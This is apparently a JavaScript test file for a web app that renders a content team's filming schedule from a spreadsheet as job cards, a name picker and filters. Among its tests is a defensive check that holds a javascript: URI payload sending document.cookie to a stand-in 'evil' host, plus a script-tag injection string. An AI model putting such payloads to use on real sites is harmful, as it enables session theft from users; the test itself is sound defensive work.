import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { parseCSV } from '../js/parse.js';
import { toJobs } from '../js/normalise.js';
import {
  escapeHtml, linkify, renderJobCard, renderPicker, renderMine,
  filterOptions, applyFilters, renderFilters,
} from '../js/views.js';

const CSV = readFileSync(new URL('./fixtures/content-schedule.csv', import.meta.url), 'utf8');
const JOBS = toJobs(parseCSV(CSV));
const byTitle = t => JOBS.find(j => j.title.trim() === t);

test('escapeHtml neutralises injection from sheet content', () => {
  assert.equal(escapeHtml('<script>alert(1)</script>'), '&lt;script&gt;alert(1)&lt;/script&gt;');
  assert.equal(escapeHtml('Tom & "Jerry"'), 'Tom &amp; &quot;Jerry&quot;');
});

test('linkify escapes first, then links', () => {
  const html = linkify('see https://example.com/a <b>x</b>');
  assert.ok(html.includes('<a href="https://example.com/a"'));
  assert.ok(html.includes('&lt;b&gt;'), 'raw HTML from the sheet must stay escaped');
});

test('a job card carries the essentials', () => {
  const html = renderJobCard(byTitle('Jumping transition reel'));
  assert.ok(html.includes('Jumping transition reel'));
  assert.ok(html.includes('NADI'));
  assert.ok(html.includes('Instagram Reel'));
  assert.ok(html.includes('Phoebe'));
  assert.ok(html.includes('drive.google.com'), 'footage folder link missing');
});

test('a job card preserves a multi-line brief', () => {
  const html = renderJobCard(byTitle('NOC countdown #1'));
  assert.ok(html.includes('Night of celebration'));
  assert.ok(html.includes('1x shot of star talking'), 'shot list missing');
});

test('empty fields are omitted entirely', () => {
  const withShotList = renderJobCard(byTitle('NOC countdown #1'));
  assert.ok(withShotList.includes('Shot list'), 'guard: this job does have a shot list');

  const html = renderJobCard(byTitle('NOC setup'));
  assert.ok(!html.includes('Shot list'), 'empty shot list should not render a heading');
  assert.ok(!html.includes('Stars'), 'empty stars should not render a Stars heading');
  assert.ok(!html.includes('FILMED'));
});

test('the Stars field renders when a job has stars', () => {
  // STARS REP is empty across the whole current fixture, so this case is
  // built by hand rather than pulled from the sheet.
  const job = {
    id: 'job-test-stars', title: 'Test job', dateLabel: '', date: null,
    locations: [], page: '', platforms: [], brief: '', briefUrls: [],
    shotList: '', folder: '', people: [], stars: ['Guest Speaker'], extras: {},
  };
  const html = renderJobCard(job);
  assert.ok(html.includes('Stars'));
  assert.ok(html.includes('Guest Speaker'));
});

test('a javascript: URI in the footage folder cell is never rendered as a link', () => {
  const job = {
    id: 'job-test-xss', title: 'Test job', dateLabel: '', date: null,
    locations: [], page: '', platforms: [], brief: '', briefUrls: [],
    shotList: '', folder: "javascript:fetch('https://evil/steal?c='+document.cookie)",
    people: [], stars: [], extras: {},
  };
  const html = renderJobCard(job);
  assert.ok(!html.includes('href="javascript:'), 'a javascript: URI must never become a clickable href');
  assert.ok(html.includes('javascript:fetch'), 'the raw value should still be visible as text, not silently dropped');
});

test('a legitimate https footage folder still links normally', () => {
  const job = {
    id: 'job-test-folder', title: 'Test job', dateLabel: '', date: null,
    locations: [], page: '', platforms: [], brief: '', briefUrls: [],
    shotList: '', folder: 'https://drive.google.com/drive/folders/abc123',
    people: [], stars: [], extras: {},
  };
  const html = renderJobCard(job);
  assert.ok(html.includes('href="https://drive.google.com/drive/folders/abc123"'));
});

test('a filled extra column does render', () => {
  const html = renderJobCard(byTitle('Day-in-the-life reel'));
  assert.ok(html.includes('NOTES'));
  assert.ok(html.includes('Flexible depending on testimonies'));
});

test('the highlighted person is marked among their crew', () => {
  const html = renderJobCard(byTitle('Jumping transition reel'), { highlight: 'Zoelynn' });
  assert.ok(html.includes('<b>Zoelynn</b>'));
});

test('the picker lists and filters names', () => {
  const names = ['Abigail', 'Emily', 'Phoebe'];
  assert.ok(renderPicker(names, '').includes('Phoebe'));
  const filtered = renderPicker(names, 'em');
  assert.ok(filtered.includes('Emily'));
  assert.ok(!filtered.includes('Phoebe'));
});

test('the picker explains an unmatched search rather than showing nothing', () => {
  const html = renderPicker(['Emily'], 'zzz');
  assert.ok(/not listed/i.test(html));
});

test('My jobs states plainly when there is nothing on today', () => {
  const html = renderMine('Sanjay', JOBS.filter(j => j.people.includes('Sanjay')), '2026-08-09');
  assert.ok(/nothing/i.test(html));
});

test('My jobs gives one coherent message when there are no jobs at all', () => {
  const html = renderMine('Nobody', [], '2026-08-09');
  assert.ok(/nothing/i.test(html));
  assert.ok(!html.includes('below'), 'should not promise jobs below when there are none at all');
});

test('My jobs shows today\'s work when there is some', () => {
  const html = renderMine('Phoebe', JOBS.filter(j => j.people.includes('Phoebe')), '2026-08-03');
  assert.ok(html.includes('im so ready for missions'));
});

test('filterOptions collects sorted distinct values', () => {
  const options = filterOptions(JOBS);
  assert.ok(options.locations.includes('NADI'));
  assert.ok(options.locations.includes('LAUTOKA'));
  assert.ok(options.platforms.includes('Instagram Reel'));
  assert.ok(options.pages.includes('College'));
  assert.equal(options.people.length, 30);
  assert.deepEqual(options.locations, [...options.locations].sort());
});

test('applyFilters with no criteria returns everything', () => {
  assert.equal(applyFilters(JOBS, {}).length, 32);
});

test('applyFilters narrows by person', () => {
  const filtered = applyFilters(JOBS, { person: 'Phoebe' });
  assert.equal(filtered.length, 4);
  assert.ok(filtered.every(j => j.people.includes('Phoebe')));
});

test('applyFilters matches any of a multi-value cell', () => {
  const filtered = applyFilters(JOBS, { location: 'LAUTOKA' });
  assert.ok(filtered.some(j => j.title === 'NOC photos'), 'multi-location job must match either location');
  assert.ok(filtered.every(j => j.locations.includes('LAUTOKA')));
});

test('applyFilters combines criteria', () => {
  const filtered = applyFilters(JOBS, { location: 'NADI', page: 'College' });
  assert.ok(filtered.every(j => j.locations.includes('NADI') && j.page === 'College'));
});

test('renderFilters marks the active option as selected', () => {
  const html = renderFilters(filterOptions(JOBS), { person: 'Emily' });
  assert.ok(html.includes('<option value="Emily" selected>'));
});
